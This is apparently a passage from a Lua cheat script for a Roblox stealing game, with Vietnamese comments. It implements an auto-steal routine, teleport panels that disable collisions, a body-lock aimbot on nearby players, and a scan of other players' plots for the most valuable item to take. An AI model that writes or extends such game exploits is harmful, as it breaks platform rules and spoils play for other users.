_G.XYRONStealBar.Set(1, "SUCCESS")
fireSteal(prompt)
_G.XYRONStealBar.Reset() -- 100% → 0 ngay
StealA.busy = false
-- tiếp tục nếu còn trong radius (heartbeat startAutoSteal sẽ pick lại)
	end)
end

function executeStealV2(prompt, part)
	-- V2: hold full then trigger when in range (simpler BloodHounds-like)
	if StealA.busy or not prompt then return end
	StealA.busy = true
	local dur = St.stealDuration or 1.4
	task.spawn(function()
local t0 = tick()
while tick() - t0 < dur do
if not StealA.enabled then
_G.XYRONStealBar.Reset()
StealA.busy = false
return
end
local r = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
if not r or not part or not part.Parent then
_G.XYRONStealBar.Reset()
StealA.busy = false
return
end
if (r.Position - part.Position).Magnitude > (St.stealRadius or 60) then
_G.XYRONStealBar.Reset()
StealA.busy = false
return
end
_G.XYRONStealBar.Set((tick() - t0) / dur, "STEALING")
task.wait()
end
_G.XYRONStealBar.Set(1, "SUCCESS")
fireSteal(prompt)
_G.XYRONStealBar.Reset() -- 100% → 0 ngay
StealA.busy = false
	end)
end

function startAutoSteal()
	StealA.enabled = true
	if StealA.conn then return end
	StealA.conn = RS.Heartbeat:Connect(function()
if not StealA.enabled or StealA.busy then return end
local prompt, part = findStealPrompt()
if prompt then
if St.stealVer == "V2" then
executeStealV2(prompt, part)
else
executeStealV1(prompt, part)
end
end
	end)
end
function stopAutoSteal()
	StealA.enabled = false
	StealA.busy = false
	if StealA.conn then pcall(function() StealA.conn:Disconnect() end) StealA.conn = nil end
	-- Chỉ về 0%, KHÔNG ẩn / destroy steal bar
	_G.AceStealBarProgress = 0
	pcall(function() if _G.StealBar and _G.StealBar.Reset then _G.StealBar.Reset() end end)
	pcall(function() if _G.XYRONStealBar and _G.XYRONStealBar.Reset then _G.XYRONStealBar.Reset() end end)
end
function setAutoSteal(on)
	-- exported below
	St.autoSteal = on and true or false
	autoStealEnabled = St.autoSteal
	autoStealRadius = tonumber(St.stealRadius) or 60
	selectedStealMode = St.stealVer or "V1"
	if St.autoSteal then startAutoSteal() else stopAutoSteal() end
	if _G.XYRONSyncAutoSteal then pcall(_G.XYRONSyncAutoSteal) end
	if _G.XYRONRefreshStealBtn then pcall(_G.XYRONRefreshStealBtn) end
	-- đảm bảo nút mobile tồn tại
	if St.autoSteal and (not actRefs or not actRefs.steal) and _G.XYRONApplyMobile then
pcall(_G.XYRONApplyMobile)
	end
	saveCfg()
end

----------------------------------------------------------------
-- PANEL TP (from XYRON, no music / no image / no sentry)
----------------------------------------------------------------
local TP = {
	base = nil, pet = nil,
	delayBase = 0.07, delayPet = 0.07,
	key = Enum.KeyCode.X,
	busy = false, markers = {},
}

_G.setAutoSteal = setAutoSteal
_G.setDestroySentry = setDestroySentry

function tpMarker(pos, col)
	local P = Instance.new("Part")
	P.Size = Vector3.new(3, 0.25, 3)
	P.Material = Enum.Material.Neon
	P.Anchored = true
	P.CanCollide = false
	P.Position = pos + Vector3.new(0, 2, 0)
	P.Color = col
	P.Name = "XYRONTP_SavePoint"
	P.Parent = workspace
	return P
end

function smoothTP(hrp, pos)
	hrp.AssemblyLinearVelocity = Vector3.zero
	hrp.AssemblyAngularVelocity = Vector3.zero
	local tw = TS:Create(hrp, TweenInfo.new(0.065, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
CFrame = CFrame.new(pos),
	})
	tw:Play()
	tw.Completed:Wait()
end

function chilliTP(hrp, targetPos, char)
	if not hrp or not targetPos then return end
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	-- equip carpet if any
	pcall(function()
for _, n in ipairs({"Flying Carpet", "Carpet", "Cloud", "Witch's Broom"}) do
local g = char:FindFirstChild(n) or LP.Backpack:FindFirstChild(n)
if g and hum then hum:EquipTool(g) break end
end
	end)
	task.wait(0.04)
	for _, p in ipairs(char:GetDescendants()) do
if p:IsA("BasePart") then pcall(function() p.CanCollide = false end) end
	end
	if hum then pcall(function() hum.PlatformStand = true end) end
	local airHeight = 95
	local airPos = Vector3.new(targetPos.X, targetPos.Y + airHeight, targetPos.Z)
	hrp.CFrame = CFrame.new(airPos)
	hrp.AssemblyLinearVelocity = Vector3.new(0, -5, 0)
	task.wait(0.05)
	hrp.AssemblyLinearVelocity = Vector3.new(0, -220, 0)
	local landY = targetPos.Y + 3
	pcall(function()
local params = RaycastParams.new()
params.FilterType = Enum.RaycastFilterType.Exclude
params.FilterDescendantsInstances = { char }
local result = workspace:Raycast(airPos, Vector3.new(0, -(airHeight + 80), 0), params)
if result then landY = result.Position.Y + 3.2 end
	end)
	local landPos = Vector3.new(targetPos.X, landY, targetPos.Z)
	local t0 = os.clock()
	while os.clock() - t0 < 0.55 do
if not hrp.Parent then break end
if hrp.Position.Y <= landY + 8 then break end
hrp.AssemblyLinearVelocity = Vector3.new(0, -220, 0)
task.wait()
	end
	for _ = 1, 6 do
if not hrp.Parent then break end
hrp.CFrame = CFrame.new(landPos)
hrp.AssemblyLinearVelocity = Vector3.zero
task.wait(0.03)
	end
	if hum then pcall(function() hum.PlatformStand = false end) end
	for _, p in ipairs(char:GetDescendants()) do
if p:IsA("BasePart") then pcall(function() p.CanCollide = true end) end
	end
end

function runPanelTP()
	if TP.busy then return end
	if not TP.base and not TP.pet then
showToast("Chua luu diem")
return
	end
	local char = LP.Character
	local hrp = char and char:FindFirstChild("HumanoidRootPart")
	if not hrp then return end
	TP.busy = true
	task.spawn(function()
pcall(function()
if (TP.base and not TP.pet) or (TP.pet and not TP.base) then
chilliTP(hrp, TP.base or TP.pet, char)
else
smoothTP(hrp, TP.base)
task.wait(TP.delayBase)
char = LP.Character or char
hrp = char and char:FindFirstChild("HumanoidRootPart") or hrp
if hrp and TP.pet then smoothTP(hrp, TP.pet) end
end
end)
TP.busy = false
if _G.XYRONRefreshTPBtn then _G.XYRONRefreshTPBtn() end
	end)
end

-- Panel TP GUI (popup)
function openPanelTP()
	local old = PlayerGui:FindFirstChild("XYRONPanelTP")
	if old then old:Destroy() end
	local gui = Instance.new("ScreenGui")
	gui.Name = "XYRONPanelTP"
	gui.ResetOnSpawn = false
	gui.IgnoreGuiInset = true
	gui.DisplayOrder = 130
	gui.Parent = PlayerGui
	local f = Instance.new("Frame")
	f.Size = UDim2.new(0, 260, 0, 320)
	f.Position = UDim2.new(0.5, -130, 0.5, -160)
	f.BackgroundColor3 = Color3.fromRGB(19, 19, 19)
	f.BorderSizePixel = 0
	f.Active = true
	f.Parent = gui
	Instance.new("UICorner", f).CornerRadius = UDim.new(0, 12)
	local st = Instance.new("UIStroke", f)
	st.Color = Color3.fromRGB(163, 163, 163)
	st.Thickness = 1.5
	-- drag
	local panelLocked = false
	do
local dragging, dragStart, startPos
f.InputBegan:Connect(function(input)
if panelLocked then return end
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
dragging = true
dragStart = input.Position
startPos = f.Position
input.Changed:Connect(function()
if input.UserInputState == Enum.UserInputState.End then
dragging = false
-- save panel pos
St._panelTPPos = {f.Position.X.Scale, f.Position.X.Offset, f.Position.Y.Scale, f.Position.Y.Offset}
saveCfg()
end
end)
end
end)
UIS.InputChanged:Connect(function(input)
if dragging and not panelLocked and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
local d = input.Position - dragStart
f.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
end
end)
	end
	local title = Instance.new("TextLabel")
	title.Size = UDim2.new(1, -120, 0, 32)
	title.Position = UDim2.new(0, 10, 0, 4)
	title.BackgroundTransparency = 1
	title.Text = "PANEL TP"
	title.TextColor3 = Color3.new(1, 1, 1)
	title.Font = Enum.Font.GothamBold
	title.TextSize = 14
	title.TextXAlignment = Enum.TextXAlignment.Left
	title.Parent = f
	local close = Instance.new("TextButton")
	close.Size = UDim2.new(0, 28, 0, 28)
	close.Position = UDim2.new(1, -34, 0, 6)
	close.BackgroundColor3 = Color3.fromRGB(34, 34, 34)
	close.Text = "X"
	close.TextColor3 = Color3.new(1, 1, 1)
	close.Font = Enum.Font.GothamBold
	close.Parent = f
	Instance.new("UICorner", close).CornerRadius = UDim.new(0, 6)
	close.MouseButton1Click:Connect(function() gui:Destroy() end)
	local lockB = Instance.new("TextButton")
	lockB.Size = UDim2.new(0, 64, 0, 24)
	lockB.Position = UDim2.new(1, -100, 0, 8)
	lockB.BackgroundColor3 = Color3.fromRGB(41, 41, 41)
	lockB.Text = "UNLOCK"
	lockB.TextColor3 = Color3.new(1,1,1)
	lockB.Font = Enum.Font.GothamBold
	lockB.TextSize = 10
	lockB.Parent = f
	Instance.new("UICorner", lockB).CornerRadius = UDim.new(0, 6)
	lockB.MouseButton1Click:Connect(function()
panelLocked = not panelLocked
lockB.Text = panelLocked and "LOCK" or "UNLOCK"
lockB.BackgroundColor3 = panelLocked and Color3.fromRGB(157, 157, 157) or Color3.fromRGB(41, 41, 41)
	end)
	-- restore pos
	if St._panelTPPos then
f.Position = UDim2.new(St._panelTPPos[1], St._panelTPPos[2], St._panelTPPos[3], St._panelTPPos[4])
	end

	local function mkBtn(text, y, col, cb)
local b = Instance.new("TextButton")
b.Size = UDim2.new(1, -24, 0, 32)
b.Position = UDim2.new(0, 12, 0, y)
b.BackgroundColor3 = col or Color3.fromRGB(51, 51, 51)
b.Text = text
b.TextColor3 = Color3.new(1, 1, 1)
b.Font = Enum.Font.GothamBold
b.TextSize = 12
b.Parent = f
Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
b.MouseButton1Click:Connect(cb)
return b
	end
	mkBtn("Luu Base (diem 1)", 44, Color3.fromRGB(178, 178, 178), function()
local hrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
if not hrp then return end
TP.base = hrp.Position
if TP.markers.base then TP.markers.base:Destroy() end
TP.markers.base = tpMarker(TP.base, Color3.fromRGB(216, 216, 216))
showToast("BASE SAVED")
if _G.XYRONRefreshTPBtn then _G.XYRONRefreshTPBtn() end
	end)
	mkBtn("Luu Pet (diem 2)", 84, Color3.fromRGB(131, 131, 131), function()
local hrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
if not hrp then return end
TP.pet = hrp.Position
if TP.markers.pet then TP.markers.pet:Destroy() end
TP.markers.pet = tpMarker(TP.pet, Color3.fromRGB(154, 154, 154))
showToast("PET SAVED")
if _G.XYRONRefreshTPBtn then _G.XYRONRefreshTPBtn() end
	end)
	mkBtn("Xoa diem", 124, Color3.fromRGB(77, 77, 77), function()
TP.base, TP.pet = nil, nil
if TP.markers.base then TP.markers.base:Destroy() end
if TP.markers.pet then TP.markers.pet:Destroy() end
TP.markers = {}
showToast("CLEARED")
if _G.XYRONRefreshTPBtn then _G.XYRONRefreshTPBtn() end
	end)
	mkBtn("TP NOW", 164, Color3.fromRGB(125, 125, 125), function()
runPanelTP()
	end)
	-- delays
	local function delayRow(label, key, y)
local t = Instance.new("TextLabel")
t.Size = UDim2.new(0.5, 0, 0, 24)
t.Position = UDim2.new(0, 12, 0, y)
t.BackgroundTransparency = 1
t.Text = label
t.TextColor3 = Color3.fromRGB(201, 201, 201)
t.TextSize = 11
t.Font = Enum.Font.Gotham
t.TextXAlignment = Enum.TextXAlignment.Left
t.Parent = f
local val = Instance.new("TextLabel")
val.Size = UDim2.new(0, 50, 0, 24)
val.Position = UDim2.new(1, -100, 0, y)
val.BackgroundTransparency = 1
val.Text = string.format("%.2f", TP[key])
val.TextColor3 = Color3.new(1, 1, 1)
val.Font = Enum.Font.GothamBold
val.TextSize = 12
val.Parent = f
for i, sign in ipairs({ "-", "+" }) do
local b = Instance.new("TextButton")
b.Size = UDim2.new(0, 24, 0, 24)
b.Position = UDim2.new(1, -40 + (i - 1) * 28 - 28, 0, y)
b.BackgroundColor3 = Color3.fromRGB(41, 41, 41)
b.Text = sign
b.TextColor3 = Color3.new(1, 1, 1)
b.Font = Enum.Font.GothamBold
b.Parent = f
Instance.new("UICorner", b).CornerRadius = UDim.new(0, 6)
b.MouseButton1Click:Connect(function()
TP[key] = math.clamp(TP[key] + (sign == "+" and 0.01 or -0.01), 0.01, 0.5)
val.Text = string.format("%.2f", TP[key])
end)
end
	end
	delayRow("Delay Base", "delayBase", 210)
	delayRow("Delay Pet", "delayPet", 240)
	-- keybind
	local keyBtn = mkBtn("PHIM TP: [" .. tostring(TP.key):gsub("Enum.KeyCode.", "") .. "]", 270, Color3.fromRGB(41, 41, 41), function() end)
	keyBtn.MouseButton1Click:Connect(function()
keyBtn.Text = "Nhan phim..."
local conn
conn = UIS.InputBegan:Connect(function(input, gp)
if gp or input.UserInputType ~= Enum.UserInputType.Keyboard then return end
TP.key = input.KeyCode
keyBtn.Text = "PHIM TP: [" .. input.KeyCode.Name .. "]"
conn:Disconnect()
end)
	end)
end

-- Center TP button when 2 points saved
do
	local tpg = Instance.new("ScreenGui")
	tpg.Name = "XYRONCenterTP"
	tpg.ResetOnSpawn = false
	tpg.IgnoreGuiInset = true
	tpg.DisplayOrder = 1002
	tpg.Parent = PlayerGui
	local btn = Instance.new("TextButton")
	btn.Name = "CenterTP"
	btn.Size = UDim2.new(0, 160, 0, 40)
	btn.Position = UDim2.new(0.5, -80, 1, -120)
	btn.BackgroundColor3 = Color3.fromRGB(31, 31, 31)
	btn.Text = "TP"
	btn.TextColor3 = Color3.new(1, 1, 1)
	btn.Font = Enum.Font.GothamBlack
	btn.TextSize = 14
	btn.Visible = false
	btn.Parent = tpg
	Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 12)
	local bst = Instance.new("UIStroke", btn)
	bst.Color = Color3.fromRGB(187, 187, 187)
	btn.MouseButton1Click:Connect(runPanelTP)
	function _G.XYRONRefreshTPBtn()
local has = TP.base ~= nil or TP.pet ~= nil
btn.Visible = has
local kn = tostring(TP.key):gsub("Enum.KeyCode.", "")
if TP.base and TP.pet then
btn.Text = "TP [" .. kn .. "]"
elseif TP.base or TP.pet then
btn.Text = "TP 1pt [" .. kn .. "]"
else
btn.Visible = false
end
	end
end

UIS.InputBegan:Connect(function(input, gp)
	if gp then return end
	if input.KeyCode == TP.key then
runPanelTP()
	end
end)


----------------------------------------------------------------
-- BODY LOCK (full XYRON Clean / BloodHounds)
----------------------------------------------------------------
local bodyLockEnabled = false
local bodyLockRange = 20
local _bodyLockConn = nil
local _blSuppressCount = 0

function bodyLockCombatActive()
	return (_G.AceNormalAimbotOn == true)
or (_G.AceAntiBypassAimbotOn == true)
or (_G.AceAntiDesyncAimbotOn == true)
or (St and St.toolAim == true and _G._RyxToolAimActive == true)
end

function getClosestTargetBody()
	local char = LP.Character
	if not char then return nil end
	local root = char:FindFirstChild("HumanoidRootPart")
	if not root then return nil end
	local closest, minDist = nil, math.huge
	for _, plr in ipairs(Players:GetPlayers()) do
if plr ~= LP and plr.Character then
local tRoot = plr.Character:FindFirstChild("HumanoidRootPart")
local hum = plr.Character:FindFirstChildOfClass("Humanoid")
if tRoot and hum and hum.Health > 0 then
local dist = (tRoot.Position - root.Position).Magnitude
if dist < minDist then
minDist = dist
closest = tRoot
end
end
end
	end
	return closest
end

-- Clean / BloodHounds body lock tick (predict + angular velocity)
function _bodyLockTick()
	local char = LP.Character
	if not char then return end
	local root = char:FindFirstChild("HumanoidRootPart")
	if not root then return end
	local hum = char:FindFirstChildOfClass("Humanoid")
	if not hum then return end
	local target = getClosestTargetBody()
	if not target then
if not hum.AutoRotate then hum.AutoRotate = true end
return
	end
	local range = tonumber(bodyLockRange) or (type(St)=="table" and tonumber(St.bodyLockRange)) or 20
	local dist = (target.Position - root.Position).Magnitude
	if dist > range then
if not hum.AutoRotate then hum.AutoRotate = true end
return
	end
	if hum.AutoRotate then hum.AutoRotate = false end
	local targetVel = target.AssemblyLinearVelocity
	local speed3 = targetVel.Magnitude
	local predictTime = math.clamp(speed3 / 80, 0.08, 0.35)
	local predictedPos = target.Position + targetVel * predictTime
	local targetHead = target.Parent and target.Parent:FindFirstChild("Head")
	local targetHeight = targetHead and targetHead.Position.Y or target.Position.Y
	local myHeight = root.Position.Y + (hum.HipHeight or 0)
	local heightDiff = targetHeight - myHeight
	local verticalCorrection = math.clamp(heightDiff * 0.15, -1.5, 1.5)
	local flatTarget = Vector3.new(predictedPos.X, root.Position.Y + verticalCorrection, predictedPos.Z)
	local toPredict = flatTarget - root.Position
	if toPredict.Magnitude > 0.1 then
local goalCF = CFrame.lookAt(root.Position, flatTarget)
local diffCF = root.CFrame:Inverse() * goalCF
local _, ry, _ = diffCF:ToEulerAnglesXYZ()
ry = math.clamp(ry, -2.5, 2.5)
root.AssemblyAngularVelocity = root.CFrame:VectorToWorldSpace(Vector3.new(0, ry * 42, 0))
	end
end

function startBodyLock()
	if _bodyLockConn then
pcall(function() _bodyLockConn:Disconnect() end)
_bodyLockConn = nil
	end
	bodyLockEnabled = true
	if type(St) == "table" then St.bodyLock = true end
	local RS_ = RS or RunService or game:GetService("RunService")
	_bodyLockConn = RS_.RenderStepped:Connect(function()
if not bodyLockEnabled then return end
if (_blSuppressCount or 0) > 0 then return end
_bodyLockTick()
	end)
end

function stopBodyLock()
	if _bodyLockConn then
pcall(function() _bodyLockConn:Disconnect() end)
_bodyLockConn = nil
	end
	bodyLockEnabled = false
	if type(St) == "table" then St.bodyLock = false end
	local c = LP.Character
	local root = c and c:FindFirstChild("HumanoidRootPart")
	if root then
root.AssemblyAngularVelocity = Vector3.zero
root.AssemblyLinearVelocity = Vector3.new(root.AssemblyLinearVelocity.X, -0.1, root.AssemblyLinearVelocity.Z)
	end
	local hum2 = c and c:FindFirstChildOfClass("Humanoid")
	if hum2 then hum2.AutoRotate = true end
end

-- Clean suppress (auto left/right / bat can pause lock)
function _suppressBodyLock()
	_blSuppressCount = (_blSuppressCount or 0) + 1
	if _blSuppressCount == 1 and bodyLockEnabled then
_blWasEnabled = true
-- only disconnect loop, keep bodyLockEnabled true for restore
if _bodyLockConn then
pcall(function() _bodyLockConn:Disconnect() end)
_bodyLockConn = nil
end
if bodyLockSetVisual then pcall(bodyLockSetVisual, false) end
if _blRestoreTimer then
pcall(task.cancel, _blRestoreTimer)
_blRestoreTimer = nil
end
_blSmoothRestore = false
	end
end

function _unsuppressBodyLock(delayed)
	if (_blSuppressCount or 0) > 0 then
_blSuppressCount = _blSuppressCount - 1
	end
	if _blSuppressCount == 0 and _blWasEnabled then
_blWasEnabled = false
local function restore()
if bodyLockEnabled then
_blSmoothRestore = true
startBodyLock()
if bodyLockSetVisual then pcall(bodyLockSetVisual, true) end
task.delay(0.5, function() _blSmoothRestore = false end)
end
_blRestoreTimer = nil
end
if delayed then
_blRestoreTimer = task.delay(1, restore)
else
restore()
end
	end
end

function setBodyLock(on)
	if on then startBodyLock() else stopBodyLock() end
	pcall(function() if saveCfg then saveCfg() end end)
end

-- sync range from config when set
function setBodyLockRange(v)
	v = math.clamp(tonumber(v) or 20, 5, 100)
	bodyLockRange = v
	St.bodyLockRange = v
	saveCfg()
end


----------------------------------------------------------------
-- UI: Panel tab + Auto Steal + InfJump mode on existing pages
----------------------------------------------------------------
task.defer(function()
	-- Auto steal on Player page
	if not pagePlayer then warn("[XYRON] pagePlayer nil") return end
	section(pagePlayer, "* — AUTO STEAL", 20)
	local function safeSetAS(on)
if type(setAutoSteal) == "function" then
setAutoSteal(on)
else
St.autoSteal = on and true or false
end
	end
	toggleNamed(pagePlayer, "Auto Steal", St.autoSteal == true, safeSetAS, 21, "autoSteal")
	-- ver modes
	local verRow = row(pagePlayer, 36, 22)
	local vl = Instance.new("TextLabel")
	vl.Size = UDim2.new(0.35, 0, 1, 0)
	vl.Position = UDim2.new(0, 10, 0, 0)
	vl.BackgroundTransparency = 1
	vl.Text = "Version"
	vl.TextColor3 = C.text
	vl.TextSize = 12
	vl.Font = Enum.Font.Gotham
	vl.TextXAlignment = Enum.TextXAlignment.Left
	vl.Parent = verRow
	for i, name in ipairs({"V1", "V2", "V3"}) do
local b = Instance.new("TextButton")
b.Size = UDim2.new(0, 40, 0, 26)
b.Position = UDim2.new(1, -140 + (i - 1) * 44, 0.5, -13)
b.BackgroundColor3 = (St.stealVer == name) and C.accent or C.box
b.Text = name
b.TextColor3 = (St.stealVer == name) and Color3.fromRGB(23, 23, 23) or C.text
b.TextSize = 11
b.Font = Enum.Font.GothamBold
b.AutoButtonColor = false
b.Active = true
b.ZIndex = 40
b.Parent = verRow
Instance.new("UICorner", b).CornerRadius = UDim.new(0, 7)
local function pickVer()
St.stealVer = name
for _, ch in ipairs(verRow:GetChildren()) do
if ch:IsA("TextButton") then
local on = ch.Text == St.stealVer
ch.BackgroundColor3 = on and C.accent or C.box
ch.TextColor3 = on and Color3.fromRGB(23, 23, 23) or C.text
end
end
-- apply mode immediately (fix non-responsive V1/V2/V3)
selectedStealMode = (name == "V1") and "Normal" or "Semi"
if name == "V2" then autoStealV2Version = "V1" end
if name == "V3" then autoStealV2Version = "V2" end
if name == "V1" then selectedStealMode = "Normal" end
autoStealRadius = tonumber(St.stealRadius) or 60
if type(setAutoSteal) == "function" and St.autoSteal then
pcall(function() setAutoSteal(true) end)
elseif _G.XYRONSyncAutoSteal then
pcall(_G.XYRONSyncAutoSteal)
end
pcall(saveCfg)
end
b.MouseButton1Click:Connect(pickVer)
b.Activated:Connect(pickVer)
	end
	toggleNamed(pagePlayer, "Pause (chi khi ON)", St.stealPause == true, function(on)
St.stealPause = on and true or false
_G.XYRONStealPause = St.stealPause
if _G.XYRONSyncAutoSteal then pcall(_G.XYRONSyncAutoSteal) end
saveCfg()
	end, 23, "stealPause")
	-- radius box
	local rr = row(pagePlayer, 36, 24)
	local rl = Instance.new("TextLabel")
	rl.Size = UDim2.new(0.5, 0, 1, 0)
	rl.Position = UDim2.new(0, 10, 0, 0)
	rl.BackgroundTransparency = 1
	rl.Text = "Steal Radius"
	rl.TextColor3 = C.text
	rl.TextSize = 12
	rl.Font = Enum.Font.Gotham
	rl.TextXAlignment = Enum.TextXAlignment.Left
	rl.Parent = rr
	numBox(rr, UDim2.new(1, -70, 0.5, -12), 56, St.stealRadius, function(v)
St.stealRadius = v
saveCfg()
	end)
	-- force scroll size so AUTO STEAL is visible
	pcall(function()
local lay = pagePlayer:FindFirstChildOfClass("UIListLayout")
if lay then
pagePlayer.CanvasSize = UDim2.new(0, 0, 0, lay.AbsoluteContentSize.Y + 40)
end
	end)

	-- InfJump mode row near inf jump if exists
	section(pagePlayer, "* — INF JUMP MODE", 217)
	local ij = row(pagePlayer, 36, 218)
	for i, name in ipairs({"hold", "manual"}) do
local b = Instance.new("TextButton")
b.Size = UDim2.new(0, 70, 0, 26)
b.Position = UDim2.new(0, 12 + (i - 1) * 80, 0.5, -13)
b.BackgroundColor3 = (St.infJumpMode == name) and C.accent or C.box
b.Text = name
b.TextColor3 = (St.infJumpMode == name) and Color3.fromRGB(23, 23, 23) or C.text
b.TextSize = 11
b.Font = Enum.Font.GothamBold
b.Parent = ij
Instance.new("UICorner", b).CornerRadius = UDim.new(0, 7)
b.MouseButton1Click:Connect(function()
setInfJumpMode(name)
for _, ch in ipairs(ij:GetChildren()) do
if ch:IsA("TextButton") then
local on = ch.Text == St.infJumpMode
ch.BackgroundColor3 = on and C.accent or C.box
ch.TextColor3 = on and Color3.fromRGB(23, 23, 23) or C.text
end
end
end)
	end

	setTab("Panel")
end)

print("[XYRON Ext] Panel TP | AutoSteal V1/V2 + bar | InfJump hold/manual | ToolAim ON")



-- ============================================================
-- TP TO BEST (Chilli style) — equip carpet + TP best brainrot
-- ============================================================
function parseGenValue(text)
	if not text then return 0 end
	text = tostring(text):gsub(",", ""):gsub("%s", ""):upper()
	-- $5M/s $1.2B 850M 7M/S 14.8B
	local best = 0
	for num, suffix in text:gmatch("([%d%.]+)([KMBTQA]?)") do
local n = tonumber(num)
if n then
local mul = 1
if suffix == "K" then mul = 1e3
elseif suffix == "M" then mul = 1e6
elseif suffix == "B" then mul = 1e9
elseif suffix == "T" then mul = 1e12
elseif suffix == "Q" or suffix == "QA" then mul = 1e15
end
local v = n * mul
if v > best then best = v end
end
	end
	return best
end

function isStealAction(prompt)
	if not prompt or not prompt:IsA("ProximityPrompt") then return false end
	local act = tostring(prompt.ActionText or ""):lower()
	local obj = tostring(prompt.ObjectText or ""):lower()
	-- EN + ES + VI (Steal)
	if act:find("steal") or act:find("robar") or act:find("steal") or act:find("steal")
or act:find("grab") or act:find("take") then
return true
	end
	if obj:find("steal") or obj:find("steal") or obj:find("steal") or obj:find("robar") then
return true
	end
	-- unicode normalize fallback
	local actRaw = tostring(prompt.ActionText or "")
	if actRaw:find("uop") or actRaw:find("Steal") or actRaw:find("steal") then return true end
	return false
end

function isOwnPlot(plot)
	if not plot then return false end
	local sign = plot:FindFirstChild("PlotSign") or plot:FindFirstChild("Sign")
	if sign then
for _, d in ipairs(sign:GetDescendants()) do
if d:IsA("BillboardGui") and (d.Name:lower():find("your") or d.Enabled) then
if d.Name:lower():find("your") or d.Name:lower():find("base") then
-- check owner attribute
end
end
end
	end
	-- attribute / string value owner
	local ok, owner = pcall(function()
return plot:GetAttribute("Owner") or plot:GetAttribute("OwnerId")
	end)
	if ok and owner and tostring(owner) == tostring(LP.UserId) then return true end
	local ok2, ownerName = pcall(function()
return plot:GetAttribute("OwnerName")
	end)
	if ok2 and ownerName and tostring(ownerName) == LP.Name then return true end
	-- YourBase billboard
	for _, d in ipairs(plot:GetDescendants()) do
if d:IsA("BillboardGui") and d.Name == "YourBase" and d.Enabled then
return true
end
	end
	return false
end

function findBestBrainrot()
	local roots = {}
	for _, name in ipairs({"Plots", "plots", "Bases", "Animals", "Pets", "Map"}) do
local f = workspace:FindFirstChild(name)
if f then table.insert(roots, f) end
	end
	if #roots == 0 then table.insert(roots, workspace) end

	local bestPrompt, bestVal, bestPart = nil, -1, nil
	local function consider(d)
if not d:IsA("ProximityPrompt") then return end
if not isStealAction(d) then return end
if d.Enabled == false then return end
-- skip own character
if LP.Character and d:IsDescendantOf(LP.Character) then return end
local part = d.Parent
if not part then return end
-- climb out of own plot
local plot = d
for _ = 1, 8 do
if not plot.Parent or plot.Parent == workspace then break end
plot = plot.Parent
if isOwnPlot(plot) then return end
end
local basePart = part:IsA("BasePart") and part
or (part:IsA("Model") and part:FindFirstChildWhichIsA("BasePart", true))
or part:FindFirstAncestorWhichIsA("BasePart")
if not basePart then return end
local val = 0
local searchRoot = part:IsA("Model") and part or part.Parent
if searchRoot then
for _, lab in ipairs(searchRoot:GetDescendants()) do
if lab:IsA("TextLabel") or lab:IsA("TextButton") then
local t = lab.Text or ""
if t:find("%$") or t:find("/s") or t:find("/S") or t:upper():find("[KMBT]") then
local v = parseGenValue(t)
if v > val then val = v end
end
end
end
end
local v2 = parseGenValue(d.ObjectText)
if v2 > val then val = v2 end
-- BillboardGui near prompt
for _, bb in ipairs(workspace:GetDescendants()) do
if bb:IsA("BillboardGui") and bb.Adornee then
local okd, dist = pcall(function()
return (bb.Adornee.Position - basePart.Position).Magnitude
end)
if okd and dist and dist < 12 then
for _, lab in ipairs(bb:GetDescendants()) do
if lab:IsA("TextLabel") then
local v = parseGenValue(lab.Text)
if v > val then val = v end
end
end
end
end
end
if val > bestVal or (val == bestVal and bestVal < 0) then
bestVal = val
bestPrompt = d
bestPart = basePart
elseif bestPrompt == nil then
bestVal = val
bestPrompt = d
bestPart = basePart
end
	end

	for _, root in ipairs(roots) do
if root == workspace then
-- limit scan
for _, d in ipairs(workspace:GetDescendants()) do
if d:IsA("ProximityPrompt") then consider(d) end
end
else
for _, plot in ipairs(root:GetChildren()) do
if not isOwnPlot(plot) then
for _, d in ipairs(plot:GetDescendants()) do
consider(d)
end
end
end
end
	end
	return bestPart, bestVal, bestPrompt
end

function equipFlyingCarpet(char)
	char = char or LP.Character
	if not char then return false end
	local hum = char:FindFirstChildOfClass("Humanoid")
	if not hum then return false end
	local names = {
"Flying Carpet", "Carpet", "Cloud", "Witch's Broom",
"Magic Carpet", "Fly Carpet", "FlyingCarpet",
	}
	for _, n in ipairs(names) do
local g = char:FindFirstChild(n) or LP.Backpack:FindFirstChild(n)
if g and g:IsA("Tool") then
pcall(function() hum:EquipTool(g) end)
return true
end
	end
	-- fuzzy
	for _, t in ipairs(LP.Backpack:GetChildren()) do
if t:IsA("Tool") then
local ln = t.Name:lower()
if ln:find("carpet") or ln:find("broom") or ln:find("cloud") or ln:find("fly") then
pcall(function() hum:EquipTool(t) end)
return true
end
end
	end
	for _, t in ipairs(char:GetChildren()) do
if t:IsA("Tool") then
local ln = t.Name:lower()
if ln:find("carpet") or ln:find("broom") or ln:find("cloud") then
return true
end
end
	end
	return false
end

local tpBestBusy = false
function tpToBestChilli()
	-- removed per request
end
_G.XYRONTpToBest = tpToBestChilli

-- UI: button on Panel + mobile + keybind
St.keys.TpBest = St.keys.TpBest or Enum.KeyCode.B

task.defer(function()
	local pagePanel = pages and pages["Panel"]
	if pagePanel then
section(pagePanel, "* — PANEL TP", 10)
-- TP BEST removed
	-- actionBtn panel removed
local info = row(pagePanel, 44, 12)
local t = Instance.new("TextLabel")
t.Size = UDim2.new(1, -10, 1, 0)
t.Position = UDim2.new(0, 6, 0, 0)
t.BackgroundTransparency = 1
t.Text = "Infinite Jump Hold/Manual — BloodHounds"
t.TextColor3 = C.textDim
t.TextSize = 10
t.Font = Enum.Font.Gotham
t.TextXAlignment = Enum.TextXAlignment.Left
t.Parent = info
	end
	-- also on Player for easy test
	if pagePlayer then
section(pagePlayer, "* — INFINITE JUMP", 40)
-- TP BEST removed
	end
end)

-- Mobile external button
task.defer(function()
	local g = Instance.new("ScreenGui")
	g.Name = "XYRONTpBestBtn"
	g.Enabled = false -- removed TP BEST
